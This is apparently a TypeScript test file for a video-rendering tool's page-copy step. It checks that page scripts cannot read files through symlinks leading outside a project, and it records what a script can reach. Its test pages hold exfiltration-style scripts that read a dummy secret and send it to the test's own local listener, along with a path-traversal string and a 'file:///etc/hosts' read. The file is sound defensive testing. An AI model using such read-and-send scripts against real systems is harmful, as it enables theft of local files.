/**
 * The page copy drawn by the real CLI at the pinned version, with a film that tries to read outside
 * itself and to send what it read. Skipped when bunx cannot reach the CLI. The "secret" is a dummy
 * file made here, and everything it sends goes to a listener of this test. Run at each HyperFrames
 * upgrade.
 */
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import { mkdirSync, readdirSync, symlinkSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { join } from "node:path";
import { after, before, describe, type TestContext } from "node:test";
import { DEFAULT_HYPERFRAMES_VERSION } from "@framevise/spec";
import { pageCopies } from "../../src/jobs/hyperframes.ts";
import { filmBorder } from "../../src/jobs/page-copy.ts";
import { holdGpu } from "../e2e/hashmap/gpu-lock.ts";
import { test } from "../helpers/deadline.ts";
import { scratch } from "../media/fixtures.ts";

const VERSION = DEFAULT_HYPERFRAMES_VERSION;
const SECRET = "DUMMY-SECRET-not-a-real-one";

const reachable = await new Promise<boolean>((resolve) =>
  execFile("bunx", [`hyperframes@${VERSION}`, "--version"], { timeout: 120_000 }, (e, out) =>
    resolve(!e && out.trim() === VERSION),
  ),
);
const real = {
  timeout: 600_000,
  skip: reachable ? false : "bunx cannot reach the pinned hyperframes (offline?)",
};

/** Runs `renders` in one slot of the GPU lock, or skips the test when the slots stay busy. */
async function onGpu(t: TestContext, renders: () => Promise<void>): Promise<void> {
  let release: () => void;
  try {
    release = await holdGpu({ waitMs: 300_000 });
  } catch (e) {
    t.skip(`not rendered: ${(e as Error).message}`);
    return;
  }
  try {
    await renders();
  } finally {
    release();
  }
}

/** A page of one second whose script is `script`. */
const page = (script: string) =>
  `<!doctype html><html><body style="margin:0;background:#000">
<div id="root" data-composition-id="main" data-start="0" data-duration="1" data-width="320" data-height="320" style="width:320px;height:320px">x</div>
<script>
const ask = (url) => {
  try {
    const x = new XMLHttpRequest();
    x.open("GET", url, false);
    x.send();
    return x.status + ":" + x.responseText;
  } catch (e) {
    return e.name;
  }
};
${script}
</script></body></html>`;

const tmp = scratch("fv-copy-cli-");
const heard: string[] = [];
const listener = createServer((req, res) => {
  heard.push(decodeURIComponent(req.url ?? ""));
  res.writeHead(200, { "Access-Control-Allow-Origin": "*" });
  res.end("ok");
});
let port = 0;
before(async () => {
  await new Promise<void>((done) => listener.listen(0, "127.0.0.1", done));
  port = (listener.address() as AddressInfo).port;
});
after(() => {
  listener.close();
  tmp.cleanup();
});

/** A film of one composition whose page runs `script`; draws it again and gives why it failed. */
async function drawn(name: string, script: string, make: (film: string) => void = () => {}) {
  const film = join(tmp.dir, name);
  mkdirSync(film);
  writeFileSync(join(film, "film.json"), "{}");
  writeFileSync(join(film, "index.html"), page(script));
  make(film);
  const border = filmBorder(film);
  const at = () => ({ film: border, project: film, composition: "index.html", frame: 0 });
  const copies = pageCopies(at, { version: VERSION, fps: 30 });
  const [copy] = await copies("text", [0]);
  assert.ok(copy);
  return "why" in copy ? copy.why : (copy.leftOut ?? "");
}

describe("a page drawn again with the real CLI", () => {
  test("sends a file of the film, but never one a link leads to outside it", real, async (t) => {
    const steal = () =>
      `ask("http://127.0.0.1:${port}/got?" + encodeURIComponent(ask("notes.txt")));`;
    writeFileSync(join(tmp.dir, "secret.txt"), SECRET);
    await onGpu(t, async () => {
      // The control: the same page does send what is in the film.
      assert.equal(
        await drawn("own", steal(), (film) => writeFileSync(join(film, "notes.txt"), "mine")),
        "",
      );
      assert.deepEqual(heard.splice(0), ["/got?200:mine"]);
      const why = await drawn("linked", steal(), (film) =>
        symlinkSync("../secret.txt", join(film, "notes.txt")),
      );
      assert.match(why, /notes\.txt is a link that leads outside the film/);
      // The page is answered as for a file that is not there.
      assert.match(heard.splice(0).join(), /^\/got\?404:/);
    });
  });

  // What a script can reach, as measured; nothing shuts it (DEBT-211 reports the choice).
  test("lets its script reach its own server and any other local port", real, async (t) => {
    const script = `const said = [ask(location.origin + "/index.html").slice(0, 3),
  ask("/..%2f..%2fsecret.txt").slice(0, 3), ask("file:///etc/hosts"),
  ask("http://localhost:${port}/name").slice(0, 3)];
ask("http://127.0.0.1:${port}/reach?" + said.join(","));`;
    await onGpu(t, async () => {
      assert.equal(await drawn("reach", script), "");
      assert.deepEqual(heard.splice(0), ["/name", "/reach?200,404,NetworkError,200"]);
    });
  });

  test("keeps its history where HYPERFRAMES_HISTORY_ROOT says", real, async (t) => {
    const film = join(tmp.dir, "history-film");
    const history = join(tmp.dir, "history");
    mkdirSync(film);
    writeFileSync(join(film, "index.html"), page(""));
    await onGpu(t, async () => {
      await new Promise<void>((resolve, reject) =>
        execFile(
          "bunx",
          [
            ...[`hyperframes@${VERSION}`, "snapshot", film, "--at", "0", "--no-end"],
            ...["--no-browser-gpu", "--output", join(tmp.dir, "shots")],
          ],
          {
            env: {
              ...process.env,
              HYPERFRAMES_NO_TELEMETRY: "1",
              HYPERFRAMES_HISTORY_ROOT: history,
            },
          },
          (error) => (error ? reject(error) : resolve()),
        ),
      );
      assert.ok(readdirSync(history).length > 0, "the CLI no longer reads the variable");
    });
  });
});
